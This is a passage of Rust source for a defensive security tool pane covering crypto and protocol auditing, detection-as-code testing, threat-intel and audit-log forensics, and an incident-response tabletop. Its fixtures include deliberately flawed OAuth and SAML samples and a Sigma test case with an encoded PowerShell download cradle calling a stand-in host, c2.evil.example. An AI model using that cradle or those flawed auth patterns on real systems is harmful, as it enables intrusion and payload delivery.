//! Native Crypto & Blue Ops (`W16`–`W17`) pane.
//!
//! Wires directly in-process to real Rust crate APIs:
//! - `penta_proxy::crypto_audit` (`W16`): OAuth2/OIDC & SAML 2.0 auditors, Nonce/IV reuse
//!   detector, Welch's t-test timing side-channel analyzer, Key zeroization static checker,
//!   and deterministic NIST/RFC Known-Answer Test (KAT) vectors.
//! - `penta_workflow::detection_runner` (`W17`): Local YARA / Sigma / Falco detection-as-code
//!   unit test runner and Git-ready Sigma YAML / Sentinel KQL / Splunk SPL exporter.
//! - `penta_core::{cti, forensics}`: CISA KEV & STIX 2.1 bundle ingestion + workspace
//!   asset/finding correlation, Okta/Entra ID/GitHub audit-log Compromise Assessment, and
//!   Purple-Team MITRE ATT&CK MTTD blind-spot analytics.
//! - `penta_agent::tabletop`: Interactive NIST SP 800-61r3 Incident Response Tabletop Simulator
//!   with progressive injects, live phase scoring, missed controls, and Markdown AAR export.

use std::collections::BTreeSet;

use penta_agent::{
    IrPhase, PhaseScoreSummary, TabletopAfterActionReport, TabletopScenario, TabletopSession,
    builtin_tabletop_scenarios,
};
use penta_core::{
    AssetGraph, AssetKind, AssetNode, AuditLogSource, CompromiseAssessmentReport,
    CtiCorrelationReport, FindingRecord, ForensicSeverity, ForensicTimeline, KevEntry,
    PurpleMttdReport, PurpleSimulationEvent, StixBundleSummary, compute_purple_mttd,
    correlate_cti_with_assets, ingest_audit_timeline, parse_kev_catalog, parse_stix_bundle,
    run_compromise_assessment,
};
use penta_proxy::{
    CryptoAuditCategory, CryptoAuditFinding, CryptoAuditSeverity, CryptoVectorSuiteReport,
    MIN_TIMING_SAMPLES_PER_CLASS, NonceSample, OAuthFlowSample, TimingAnalysisReport,
    analyze_timing_side_channel, audit_key_zeroization_source, audit_oauth_oidc_flow,
    audit_saml_assertion, detect_nonce_iv_reuse, run_crypto_test_vectors,
};
use penta_workflow::{
    DetectionRuleInput, DetectionRuleKind, DetectionRulePack, DetectionTestCase,
    DetectionTestReport, export_detection_rule_pack, run_detection_test_suite,
};
use serde_json::json;
use weft::kit::{CodeEditor, MenuOption, Tone};
use weft::{Act, Align, Builtin, Cursor, Cx, El, Role, TextAlign, col, row};

use crate::App;
use crate::panes::Pane;
use crate::ui::tool::{
    detail, note, option_row, preview, region, result_scroll, select_w, summary, tone_ink,
};
use crate::ui::{self, FadeScroll, Item, Kind, Tokens, grid, space};

const TAB_LABELS: [&str; 4] = [
    "Crypto and protocols",
    "Detection as code",
    "CTI and forensics",
    "IR tabletop",
];

const CRYPTO_TOOL_LABELS: [&str; 4] = [
    "OAuth 2 and OIDC",
    "SAML 2.0",
    "Nonce and timing",
    "Key zeroization",
];

const DETECTION_ENGINE_LABELS: [&str; 3] = ["YARA", "Sigma", "Falco"];
const EXPORT_FORMAT_LABELS: [&str; 3] = ["Sigma YAML", "Sentinel KQL", "Splunk SPL"];
const AUDIT_SOURCE_LABELS: [&str; 3] =
    ["Okta system log", "Microsoft Entra ID", "GitHub audit log"];
const CTI_VIEW_LABELS: [&str; 3] = ["Threat intel", "Audit log", "Purple team"];

// ---- Domain Selectors ---------------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum BlueCryptoTab {
    #[default]
    CryptoAudit,
    DetectionRunner,
    CtiForensics,
    IrTabletop,
}

impl BlueCryptoTab {
    fn index(self) -> usize {
        match self {
            Self::CryptoAudit => 0,
            Self::DetectionRunner => 1,
            Self::CtiForensics => 2,
            Self::IrTabletop => 3,
        }
    }

    fn from_index(idx: usize) -> Self {
        match idx {
            1 => Self::DetectionRunner,
            2 => Self::CtiForensics,
            3 => Self::IrTabletop,
            _ => Self::CryptoAudit,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum CryptoTool {
    #[default]
    OAuthOidc,
    SamlXml,
    NonceAndTiming,
    KeyZeroization,
}

impl CryptoTool {
    fn index(self) -> usize {
        match self {
            Self::OAuthOidc => 0,
            Self::SamlXml => 1,
            Self::NonceAndTiming => 2,
            Self::KeyZeroization => 3,
        }
    }

    fn from_index(idx: usize) -> Self {
        match idx {
            1 => Self::SamlXml,
            2 => Self::NonceAndTiming,
            3 => Self::KeyZeroization,
            _ => Self::OAuthOidc,
        }
    }
}

/// What the CTI and forensics section works on: the threat feeds, an identity provider's
/// audit log, or purple-team simulation events.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum CtiView {
    #[default]
    ThreatIntel,
    AuditLog,
    PurpleTeam,
}

impl CtiView {
    fn index(self) -> usize {
        match self {
            Self::ThreatIntel => 0,
            Self::AuditLog => 1,
            Self::PurpleTeam => 2,
        }
    }

    fn from_index(idx: usize) -> Self {
        match idx {
            1 => Self::AuditLog,
            2 => Self::PurpleTeam,
            _ => Self::ThreatIntel,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ExportFormat {
    #[default]
    SigmaYaml,
    Kql,
    Spl,
}

impl ExportFormat {
    fn index(self) -> usize {
        match self {
            Self::SigmaYaml => 0,
            Self::Kql => 1,
            Self::Spl => 2,
        }
    }

    fn from_index(idx: usize) -> Self {
        match idx {
            1 => Self::Kql,
            2 => Self::Spl,
            _ => Self::SigmaYaml,
        }
    }
}

fn detection_kind_index(kind: DetectionRuleKind) -> usize {
    match kind {
        DetectionRuleKind::Yara => 0,
        DetectionRuleKind::Sigma => 1,
        DetectionRuleKind::Falco => 2,
    }
}

fn detection_kind_from_index(idx: usize) -> DetectionRuleKind {
    match idx {
        1 => DetectionRuleKind::Sigma,
        2 => DetectionRuleKind::Falco,
        _ => DetectionRuleKind::Yara,
    }
}

fn audit_source_index(source: AuditLogSource) -> usize {
    match source {
        AuditLogSource::Okta => 0,
        AuditLogSource::EntraId => 1,
        AuditLogSource::GitHub => 2,
    }
}

fn audit_source_from_index(idx: usize) -> AuditLogSource {
    match idx {
        1 => AuditLogSource::EntraId,
        2 => AuditLogSource::GitHub,
        _ => AuditLogSource::Okta,
    }
}

// ---- Deterministic Built-in Samples & Parsers ---------------------------------------------

#[must_use]
pub fn sample_oauth_flow_json(hardened: bool) -> String {
    if hardened {
        serde_json::to_string_pretty(&json!({
            "response_type": "code",
            "redirect_uri": "https://app.corp.example/oauth/callback",
            "registered_redirect_uris": ["https://app.corp.example/oauth/callback"],
            "code_challenge": "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM",
            "code_challenge_method": "S256",
            "state": "st_8f3d9a1c72e44b90a11b20c4",
            "prior_states": ["st_00112233445566778899aabb"],
            "nonce": "nc_99c0e1ab44824f68b2e73a11",
            "prior_nonces": ["nc_11223344556677889900aabb"],
            "scopes": ["openid", "profile"],
            "jwt_alg": "EdDSA"
        }))
        .unwrap_or_default()
    } else {
        serde_json::to_string_pretty(&json!({
            "response_type": "code token",
            "redirect_uri": "https://evil.app.corp.example/oauth/../redirect",
            "registered_redirect_uris": ["https://*.corp.example/oauth/callback"],
            "code_challenge": "plain-verifier-exposed",
            "code_challenge_method": "plain",
            "state": "fixed-state-123",
            "prior_states": ["fixed-state-123"],
            "nonce": null,
            "scopes": ["openid", "profile", "email"],
            "jwt_alg": "HS256",
            "jwt_hmac_key_bytes": 12,
            "jwt_key_hint": "dev-secret"
        }))
        .unwrap_or_default()
    }
}

#[must_use]
pub fn sample_saml_xml(hardened: bool) -> String {
    if hardened {
        r##"<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" xmlns:ds="http://www.w3.org/2000/09/xmldsig#" ID="_resp_9001" InResponseTo="_authn_req_42">
  <saml:Assertion ID="_assert_1001" Version="2.0">
    <saml:Issuer>https://idp.corp.example/saml</saml:Issuer>
    <ds:Signature>
      <ds:SignedInfo>
        <ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/>
        <ds:Reference URI="#_assert_1001">
          <ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>
        </ds:Reference>
      </ds:SignedInfo>
    </ds:Signature>
    <saml:Subject>
      <saml:NameID>alice@corp.example</saml:NameID>
      <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml:SubjectConfirmationData InResponseTo="_authn_req_42" NotOnOrAfter="2026-04-02T12:15:00Z"/>
      </saml:SubjectConfirmation>
    </saml:Subject>
    <saml:Conditions NotBefore="2026-04-02T12:00:00Z" NotOnOrAfter="2026-04-02T12:15:00Z"/>
  </saml:Assertion>
</samlp:Response>"##
            .to_string()
    } else {
        r##"<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" xmlns:ds="http://www.w3.org/2000/09/xmldsig#" ID="_resp_xsw">
  <saml:Assertion ID="_assert_attacker" Version="2.0">
    <saml:Subject>
      <saml:NameID>admin@corp.example<!--comment-->.evil.example</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
  <saml:Assertion ID="_assert_legit" Version="2.0">
    <ds:Signature>
      <ds:SignedInfo>
        <ds:SignatureMethod Algorithm="http://www.w3.org/2000/09/xmldsig#rsa-sha1"/>
        <ds:Reference URI="">
          <ds:DigestMethod Algorithm="http://www.w3.org/2000/09/xmldsig#sha1"/>
        </ds:Reference>
      </ds:SignedInfo>
    </ds:Signature>
    <saml:Subject>
      <saml:NameID>bob@corp.example</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>"##
            .to_string()
    }
}

#[must_use]
pub fn sample_nonce_samples_json() -> String {
    serde_json::to_string_pretty(&json!([
        {
            "key_id": "kms-aead-prod-01",
            "algorithm": "AES-256-GCM",
            "nonce_hex": "00112233445566778899aabb",
            "context": "session-cookie-encrypt#1"
        },
        {
            "key_id": "kms-aead-prod-01",
            "algorithm": "AES-256-GCM",
            "nonce_hex": "00112233445566778899aabb",
            "context": "session-cookie-encrypt#2"
        },
        {
            "key_id": "legacy-cbc-02",
            "algorithm": "AES-128-CBC",
            "nonce_hex": "00000000000000000000000000000000",
            "context": "token-iv-init"
        },
        {
            "key_id": "legacy-cbc-02",
            "algorithm": "AES-128-CBC",
            "nonce_hex": "00000000000000000000000000000001",
            "context": "token-iv-seq-1"
        },
        {
            "key_id": "legacy-cbc-02",
            "algorithm": "AES-128-CBC",
            "nonce_hex": "00000000000000000000000000000002",
            "context": "token-iv-seq-2"
        }
    ]))
    .unwrap_or_default()
}

#[must_use]
pub fn sample_timing_series(leaky: bool) -> (String, String) {
    if leaky {
        (
            "1002, 1008, 995, 1011, 1004, 998, 1006, 1001, 1009, 997".to_string(),
            "1185, 1192, 1179, 1198, 1188, 1181, 1194, 1186, 1190, 1184".to_string(),
        )
    } else {
        (
            "1002, 1008, 995, 1011, 1004, 998, 1006, 1001, 1009, 997".to_string(),
            "1004, 1007, 996, 1010, 1003, 999, 1005, 1002, 1008, 998".to_string(),
        )
    }
}

#[must_use]
pub fn sample_zeroization_source(hardened: bool) -> String {
    if hardened {
        r#"use zeroize::Zeroizing;

pub fn derive_session_key(input: &[u8]) -> Zeroizing<[u8; 32]> {
    let mut session_key = Zeroizing::new([0u8; 32]);
    let take = input.len().min(32);
    session_key[..take].copy_from_slice(&input[..take]);
    session_key
}"#
        .to_string()
    } else {
        r#"// Vulnerable C / Rust secret key handling without explicit zeroization
void decrypt_token(const uint8_t *ct, size_t len) {
    uint8_t aes_key[32];
    uint8_t shared_secret[32];
    load_key(aes_key, 32);
    run_decrypt(aes_key, shared_secret, ct, len);
    memset(aes_key, 0, sizeof(aes_key)); // Compiler may optimize dead store away
}"#
        .to_string()
    }
}

/// Parse comma- or whitespace-separated nanosecond timing readings into `Vec<u64>`.
pub fn parse_timing_csv(raw: &str) -> Result<Vec<u64>, String> {
    let mut out = Vec::new();
    for token in raw.split(|c: char| c == ',' || c == ';' || c.is_whitespace()) {
        let trimmed = token.trim();
        if trimmed.is_empty() {
            continue;
        }
        let val = trimmed.parse::<u64>().map_err(|_| {
            format!(
                "Invalid nanosecond sample '{}' (expected unsigned integer).",
                truncate_chars(trimmed, 24)
            )
        })?;
        out.push(val);
    }
    if out.is_empty() {
        return Err("Timing series is empty; provide at least 2 nanosecond readings.".to_string());
    }
    Ok(out)
}

#[must_use]
pub fn sample_detection_bundle(kind: DetectionRuleKind) -> (String, String) {
    match kind {
        DetectionRuleKind::Yara => {
            let rule = r#"rule SuspiciousEncodedDropper {
    meta:
        description = "Detects PE header combined with encoded PowerShell command"
    strings:
        $mz = { 4D 5A ?? 00 }
        $ps = "powershell -enc" nocase
        $benign = "SIGNED_ALLOWLIST_UNIT"
    condition:
        $mz and $ps and not $benign
}"#
            .to_string();
            let cases = vec![
                DetectionTestCase {
                    id: "pos-encoded-dropper".to_string(),
                    description: "MZ binary header + PowerShell -ENC payload".to_string(),
                    expected_match: true,
                    payload: String::new(),
                    payload_hex: Some(
                        "4d5a9000506f7765725368656c6c202d454e432053514242".to_string(),
                    ),
                },
                DetectionTestCase {
                    id: "neg-signed-allowlist".to_string(),
                    description: "Excluded by signed allowlist marker".to_string(),
                    expected_match: false,
                    payload: String::new(),
                    payload_hex: Some(
                        "4d5a9000706f7765727368656c6c202d656e63205349474e45445f414c4c4f574c4953545f554e4954"
                            .to_string(),
                    ),
                },
                DetectionTestCase {
                    id: "neg-benign-text".to_string(),
                    description: "Plain documentation text without PE header".to_string(),
                    expected_match: false,
                    payload: "powershell -enc usage documentation example".to_string(),
                    payload_hex: None,
                },
            ];
            (
                rule,
                serde_json::to_string_pretty(&cases).unwrap_or_default(),
            )
        }
        DetectionRuleKind::Sigma => {
            let rule = r#"title: Encoded PowerShell Download Cradle
id: 9b2a1c4d-0001-4000-8000-000000000001
level: high
logsource:
  category: process_creation
  product: windows
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_cli:
    CommandLine|contains|all:
      - '-enc'
      - 'http'
  filter_system:
    User|startswith: 'NT AUTHORITY\'
  condition: selection_img and selection_cli and not filter_system"#
                .to_string();
            let cases = vec![
                DetectionTestCase {
                    id: "pos-user-cradle".to_string(),
                    description: "User-launched encoded download cradle".to_string(),
                    expected_match: true,
                    payload: r#"{"Image":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe","CommandLine":"powershell.exe -enc aHR0cA== http://c2.evil.example/stager","User":"CORP\\alice"}"#.to_string(),
                    payload_hex: None,
                },
                DetectionTestCase {
                    id: "neg-system-service".to_string(),
                    description: "Filtered SYSTEM maintenance task".to_string(),
                    expected_match: false,
                    payload: r#"{"Image":"C:\\Program Files\\PowerShell\\pwsh.exe","CommandLine":"pwsh -enc abc http://internal.local/health","User":"NT AUTHORITY\\SYSTEM"}"#.to_string(),
                    payload_hex: None,
                },
                DetectionTestCase {
                    id: "neg-no-http".to_string(),
                    description: "Missing http token required by |all".to_string(),
                    expected_match: false,
                    payload: r#"{"Image":"C:\\Windows\\powershell.exe","CommandLine":"powershell -enc localonly","User":"CORP\\bob"}"#.to_string(),
                    payload_hex: None,
                },
            ];
            (
                rule,
                serde_json::to_string_pretty(&cases).unwrap_or_default(),
            )
        }
        DetectionRuleKind::Falco => {
            let rule = r#"- rule: Container Interactive Shell Spawned
  desc: Detects shell execution inside a running container
  condition: evt.type = execve and container.id != host and proc.name in (bash, sh, dash) and not fd.name contains /usr/local/healthcheck
  output: "Shell spawned in container (proc=%proc.name container=%container.id)"
  priority: WARNING"#
                .to_string();
            let cases = vec![
                DetectionTestCase {
                    id: "pos-container-bash".to_string(),
                    description: "Interactive bash spawned inside container".to_string(),
                    expected_match: true,
                    payload: r#"{"evt.type":"execve","container.id":"c9f8e7d6","proc.name":"bash","fd.name":"/bin/bash"}"#.to_string(),
                    payload_hex: None,
                },
                DetectionTestCase {
                    id: "neg-host-shell".to_string(),
                    description: "Host maintenance shell excluded".to_string(),
                    expected_match: false,
                    payload: r#"{"evt.type":"execve","container.id":"host","proc.name":"bash","fd.name":"/bin/bash"}"#.to_string(),
                    payload_hex: None,
                },
                DetectionTestCase {
                    id: "neg-healthcheck".to_string(),
                    description: "Container healthcheck probe excluded".to_string(),
                    expected_match: false,
                    payload: r#"{"evt.type":"execve","container.id":"c9f8e7d6","proc.name":"sh","fd.name":"/usr/local/healthcheck/probe.sh"}"#.to_string(),
                    payload_hex: None,
                },
            ];
            (
                rule,
                serde_json::to_string_pretty(&cases).unwrap_or_default(),
            )
        }
    }
}

#[must_use]
pub fn sample_kev_json() -> String {
    serde_json::to_string_pretty(&json!({
        "title": "CISA Catalog of Known Exploited Vulnerabilities",
        "catalogVersion": "2026.04.01",
        "vulnerabilities": [
            {
                "cveID": "CVE-2024-3400",
                "vendorProject": "Palo Alto Networks",
                "product": "PAN-OS",
                "vulnerabilityName": "PAN-OS GlobalProtect Command Injection",
                "dateAdded": "2024-04-12",
                "dueDate": "2024-04-19",
                "knownRansomwareCampaignUse": "Known",
                "shortDescription": "OS command injection in GlobalProtect gateway telemetry."
            },
            {
                "cveID": "CVE-2021-44228",
                "vendorProject": "Apache",
                "product": "Log4j2",
                "vulnerabilityName": "Apache Log4j2 Remote Code Execution",
                "dateAdded": "2021-12-10",
                "dueDate": "2021-12-24",
                "knownRansomwareCampaignUse": "Known",
                "shortDescription": "JNDI lookup remote code execution in Log4j2."
            }
        ]
    }))
    .unwrap_or_default()
}

#[must_use]
pub fn sample_stix_json() -> String {
    serde_json::to_string_pretty(&json!({
        "type": "bundle",
        "id": "bundle--11111111-1111-4111-8111-111111111111",
        "objects": [
            {
                "type": "indicator",
                "id": "indicator--c2-beacon-01",
                "name": "C2 Beacon Infrastructure",
                "pattern_type": "stix",
                "pattern": "[ipv4-addr:value = '198.51.100.42' OR domain-name:value = 'c2.evil.example' OR url:value = 'https://c2.evil.example/gate']",
                "labels": ["malicious-activity", "c2"]
            },
            {
                "type": "malware",
                "id": "malware--nightowl-01",
                "name": "NightOwl Loader",
                "is_family": true,
                "malware_types": ["trojan", "downloader"]
            },
            {
                "type": "threat-actor",
                "id": "threat-actor--velvet-lynx",
                "name": "Velvet Lynx",
                "threat_actor_types": ["crime-syndicate"],
                "aliases": ["UNC-9999"],
                "sophistication": "advanced"
            },
            {
                "type": "vulnerability",
                "id": "vulnerability--panos-3400",
                "name": "PAN-OS Gateway RCE",
                "external_references": [
                    { "source_name": "cve", "external_id": "CVE-2024-3400" }
                ]
            }
        ]
    }))
    .unwrap_or_default()
}

#[must_use]
pub fn sample_audit_log(source: AuditLogSource) -> String {
    match source {
        AuditLogSource::Okta => serde_json::to_string_pretty(&json!([
            {
                "uuid": "okta-ev-1",
                "published": "2026-04-01T10:00:00.000Z",
                "eventType": "user.mfa.factor.deactivate",
                "actor": { "alternateId": "alice@corp.example" },
                "target": [{ "alternateId": "alice@corp.example" }],
                "client": {
                    "ipAddress": "198.51.100.20",
                    "geographicalContext": { "country": "US", "city": "Ashburn" }
                },
                "outcome": { "result": "SUCCESS" },
                "displayMessage": "User deactivated Okta Verify"
            },
            {
                "uuid": "okta-ev-2",
                "published": "2026-04-01T10:08:00.000Z",
                "eventType": "user.session.start",
                "actor": { "alternateId": "alice@corp.example" },
                "client": {
                    "ipAddress": "203.0.113.88",
                    "geographicalContext": { "country": "DE", "city": "Frankfurt" }
                },
                "outcome": { "result": "SUCCESS" }
            }
        ]))
        .unwrap_or_default(),
        AuditLogSource::EntraId => serde_json::to_string_pretty(&json!({
            "value": [
                {
                    "id": "entra-1",
                    "activityDateTime": "2026-04-02T12:00:00Z",
                    "activityDisplayName": "Consent to application",
                    "initiatedBy": {
                        "user": {
                            "userPrincipalName": "bob@corp.example",
                            "ipAddress": "198.51.100.55"
                        }
                    },
                    "targetResources": [{ "displayName": "SyncHelperApp" }],
                    "result": "success",
                    "resultReason": "Granted Mail.Read offline_access"
                },
                {
                    "id": "entra-2",
                    "activityDateTime": "2026-04-02T12:05:00Z",
                    "activityDisplayName": "Add member to role",
                    "initiatedBy": {
                        "user": {
                            "userPrincipalName": "bob@corp.example",
                            "ipAddress": "198.51.100.55"
                        }
                    },
                    "targetResources": [{ "displayName": "Global Administrator" }],
                    "result": "success"
                }
            ]
        }))
        .unwrap_or_default(),
        AuditLogSource::GitHub => {
            let base_ms: i64 = 1_775_000_000_000;
            [
                json!({
                    "_document_id": "gh-1",
                    "@timestamp": base_ms,
                    "actor": "carol",
                    "action": "personal_access_token.access_granted",
                    "org": "acme",
                    "actor_ip": "198.51.100.1"
                })
                .to_string(),
                json!({
                    "_document_id": "gh-2",
                    "@timestamp": base_ms + 60_000,
                    "actor": "carol",
                    "action": "git.clone",
                    "repo": "acme/payments",
                    "actor_ip": "198.51.100.2"
                })
                .to_string(),
                json!({
                    "_document_id": "gh-3",
                    "@timestamp": base_ms + 120_000,
                    "actor": "carol",
                    "action": "git.clone",
                    "repo": "acme/auth-core",
                    "actor_ip": "198.51.100.3"
                })
                .to_string(),
                json!({
                    "_document_id": "gh-4",
                    "@timestamp": base_ms + 180_000,
                    "actor": "carol",
                    "action": "repo.download_zip",
                    "repo": "acme/infra-terraform",
                    "actor_ip": "198.51.100.3"
                })
                .to_string(),
            ]
            .join("\n")
        }
    }
}

#[must_use]
pub fn sample_purple_simulations_json() -> String {
    let sims = vec![
        PurpleSimulationEvent {
            simulation_id: "sim-01".to_string(),
            attack_technique_id: "T1098".to_string(),
            technique_name: "Account Manipulation".to_string(),
            executed_at_secs: 1_700_001_000,
            detected_at_secs: Some(1_700_001_035),
            alert_source: Some("siem".to_string()),
        },
        PurpleSimulationEvent {
            simulation_id: "sim-02".to_string(),
            attack_technique_id: "T1098".to_string(),
            technique_name: "Account Manipulation".to_string(),
            executed_at_secs: 1_700_002_000,
            detected_at_secs: Some(1_700_002_095),
            alert_source: Some("siem".to_string()),
        },
        PurpleSimulationEvent {
            simulation_id: "sim-03".to_string(),
            attack_technique_id: "T1556".to_string(),
            technique_name: "Modify Authentication Process".to_string(),
            executed_at_secs: 1_700_003_000,
            detected_at_secs: Some(1_700_003_240),
            alert_source: Some("idp-alert".to_string()),
        },
        PurpleSimulationEvent {
            simulation_id: "sim-04".to_string(),
            attack_technique_id: "T1078".to_string(),
            technique_name: "Valid Accounts".to_string(),
            executed_at_secs: 1_700_004_000,
            detected_at_secs: Some(1_700_004_120),
            alert_source: Some("edr".to_string()),
        },
        PurpleSimulationEvent {
            simulation_id: "sim-05".to_string(),
            attack_technique_id: "T1528".to_string(),
            technique_name: "Steal Application Access Token".to_string(),
            executed_at_secs: 1_700_005_000,
            detected_at_secs: None,
            alert_source: None,
        },
    ];
    serde_json::to_string_pretty(&sims).unwrap_or_default()
}

fn augment_with_sample_cti_target(graph: &mut AssetGraph, findings: &mut Vec<FindingRecord>) {
    graph.upsert_node(AssetNode {
        id: "host:sample-edge-gw".to_string(),
        kind: AssetKind::Host,
        label: "edge-gw.corp.local (198.51.100.42)".to_string(),
        metadata: json!({"cves": ["CVE-2024-3400"], "sample": true}),
    });
    findings.push(FindingRecord {
        id: "SAMPLE-KEV-001".to_string(),
        title: "PAN-OS GlobalProtect command injection (CVE-2024-3400)".to_string(),
        severity: "high".to_string(),
        vuln_class: "CVE-2024-3400".to_string(),
        status: "verified".to_string(),
        asset_id: Some("host:sample-edge-gw".to_string()),
        traffic_id: None,
        summary: "Observed outbound callback to c2.evil.example from edge gateway.".to_string(),
        poc_script: None,
        created_at_ms: 1_700_000_000_000,
    });
}

/// Compute live NIST SP 800-61r3 phase scores from a running or completed `TabletopSession`.
#[must_use]
pub fn live_phase_breakdown(session: &TabletopSession) -> Vec<PhaseScoreSummary> {
    let evals = session.evaluations();
    IrPhase::ALL
        .into_iter()
        .map(|phase| {
            let mut inject_count = 0usize;
            let mut earned = 0u32;
            let mut max = 0u32;
            for ev in evals.iter().filter(|e| e.phase == phase) {
                inject_count += 1;
                earned = earned.saturating_add(ev.earned_points);
                max = max.saturating_add(ev.max_points);
            }
            let score_percent = if max == 0 {
                0
            } else {
                let pct = (u64::from(earned) * 100 + u64::from(max) / 2) / u64::from(max);
                u8::try_from(pct.min(100)).unwrap_or(100)
            };
            PhaseScoreSummary {
                phase,
                inject_count,
                earned_points: earned,
                max_points: max,
                score_percent,
            }
        })
        .collect()
}

/// Collect unique missed controls observed across completed tabletop injects so far.
#[must_use]
pub fn live_missed_controls(session: &TabletopSession) -> Vec<String> {
    session
        .evaluations()
        .iter()
        .flat_map(|ev| ev.missed_controls.iter().cloned())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect()
}

// ---- Pane State ---------------------------------------------------------------------------

pub struct State {
    loaded: bool,
    tab: BlueCryptoTab,
    splits: ui::tool::Splits,

    // Tab 1: Crypto & Protocols (W16)
    crypto_tool: CryptoTool,
    finding_sel: usize,
    crypto_tool_open: bool,
    oauth_input: String,
    saml_input: String,
    nonce_input: String,
    timing_baseline_input: String,
    timing_candidate_input: String,
    zeroize_input: String,
    crypto_findings: Vec<CryptoAuditFinding>,
    timing_report: Option<TimingAnalysisReport>,
    kat_report: Option<CryptoVectorSuiteReport>,
    crypto_error: Option<String>,

    // Tab 2: Detection-as-Code (W17)
    det_kind: DetectionRuleKind,
    det_kind_open: bool,
    det_rule_input: String,
    det_fixtures_input: String,
    det_report: Option<DetectionTestReport>,
    det_pack: Option<DetectionRulePack>,
    det_export_format: ExportFormat,
    det_export_open: bool,
    det_error: Option<String>,

    // Tab 3: CTI & Forensics
    cti_view: CtiView,
    cti_view_open: bool,
    kev_input: String,
    stix_input: String,
    kev_entries: Vec<KevEntry>,
    stix_summary: Option<StixBundleSummary>,
    cti_include_sample_target: bool,
    workspace_asset_count: usize,
    workspace_finding_count: usize,
    cti_report: Option<CtiCorrelationReport>,
    cti_error: Option<String>,

    audit_source: AuditLogSource,
    audit_source_open: bool,
    audit_input: String,
    audit_timeline: Option<ForensicTimeline>,
    audit_report: Option<CompromiseAssessmentReport>,
    audit_sel: usize,
    audit_error: Option<String>,

    purple_input: String,
    purple_report: Option<PurpleMttdReport>,
    purple_error: Option<String>,

    // Tab 4: IR Tabletop Simulator (NIST SP 800-61r3)
    tabletop_scenarios: Vec<TabletopScenario>,
    tabletop_scenario_idx: usize,
    tabletop_scenario_open: bool,
    tabletop_session: Option<TabletopSession>,
    tabletop_selected_choice: Option<String>,
    tabletop_rationale_input: String,
    tabletop_aar: Option<TabletopAfterActionReport>,
    tabletop_error: Option<String>,
}

impl State {
    /// Drops the last correlation, so a feed that fails to parse does not leave its old
    /// counts and matches on screen beside the error.
    fn clear_cti(&mut self) {
        self.kev_entries.clear();
        self.stix_summary = None;
        self.cti_report = None;
    }
}

impl Default for State {
    fn default() -> Self {
        let oauth_input = sample_oauth_flow_json(false);
        let saml_input = sample_saml_xml(false);
        let nonce_input = sample_nonce_samples_json();
        let (timing_baseline_input, timing_candidate_input) = sample_timing_series(true);
        let zeroize_input = sample_zeroization_source(false);

        let initial_oauth_findings = serde_json::from_str::<OAuthFlowSample>(&oauth_input)
            .map(|sample| audit_oauth_oidc_flow(&sample))
            .unwrap_or_default();
        let initial_timing = match (
            parse_timing_csv(&timing_baseline_input),
            parse_timing_csv(&timing_candidate_input),
        ) {
            (Ok(b), Ok(c)) => Some(analyze_timing_side_channel(&b, &c)),
            _ => None,
        };
        let kat_report = Some(run_crypto_test_vectors());

        let det_kind = DetectionRuleKind::Sigma;
        let (det_rule_input, det_fixtures_input) = sample_detection_bundle(det_kind);
        let det_rule_obj = DetectionRuleInput {
            kind: det_kind,
            source: det_rule_input.clone(),
        };
        let det_cases =
            serde_json::from_str::<Vec<DetectionTestCase>>(&det_fixtures_input).unwrap_or_default();
        let det_report = run_detection_test_suite(&det_rule_obj, &det_cases).ok();
        let det_pack = export_detection_rule_pack(&det_rule_obj).ok();

        let kev_input = sample_kev_json();
        let stix_input = sample_stix_json();
        let kev_entries = parse_kev_catalog(&kev_input).unwrap_or_default();
        let stix_summary = parse_stix_bundle(&stix_input).ok();

        let audit_source = AuditLogSource::Okta;
        let audit_input = sample_audit_log(audit_source);
        let audit_timeline = ingest_audit_timeline(audit_source, &audit_input).ok();
        let audit_report = audit_timeline.as_ref().map(run_compromise_assessment);

        let purple_input = sample_purple_simulations_json();
        let purple_report = serde_json::from_str::<Vec<PurpleSimulationEvent>>(&purple_input)
            .ok()
            .map(|sims| compute_purple_mttd(&sims));

        let tabletop_scenarios = builtin_tabletop_scenarios();
        let tabletop_session = tabletop_scenarios
            .first()
            .and_then(|s| TabletopSession::start(&s.id).ok());
        let tabletop_selected_choice = tabletop_session
            .as_ref()
            .and_then(TabletopSession::current_inject)
            .and_then(|inj| inj.choices.first())
            .map(|c| c.id.clone());

        Self {
            loaded: false,
            tab: BlueCryptoTab::CryptoAudit,
            splits: ui::tool::Splits::default(),

            crypto_tool: CryptoTool::OAuthOidc,
            finding_sel: 0,
            crypto_tool_open: false,
            oauth_input,
            saml_input,
            nonce_input,
            timing_baseline_input,
            timing_candidate_input,
            zeroize_input,
            crypto_findings: initial_oauth_findings,
            timing_report: initial_timing,
            kat_report,
            crypto_error: None,

            det_kind,
            det_kind_open: false,
            det_rule_input,
            det_fixtures_input,
            det_report,
            det_pack,
            det_export_format: ExportFormat::SigmaYaml,
            det_export_open: false,
            det_error: None,

            cti_view: CtiView::ThreatIntel,
            cti_view_open: false,
            kev_input,
            stix_input,
            kev_entries,
            stix_summary,
            cti_include_sample_target: false,
            workspace_asset_count: 0,
            workspace_finding_count: 0,
            cti_report: None,
            cti_error: None,

            audit_source,
            audit_source_open: false,
            audit_input,
            audit_timeline,
            audit_report,
            audit_sel: 0,
            audit_error: None,

            purple_input,
            purple_report,
            purple_error: None,

            tabletop_scenarios,
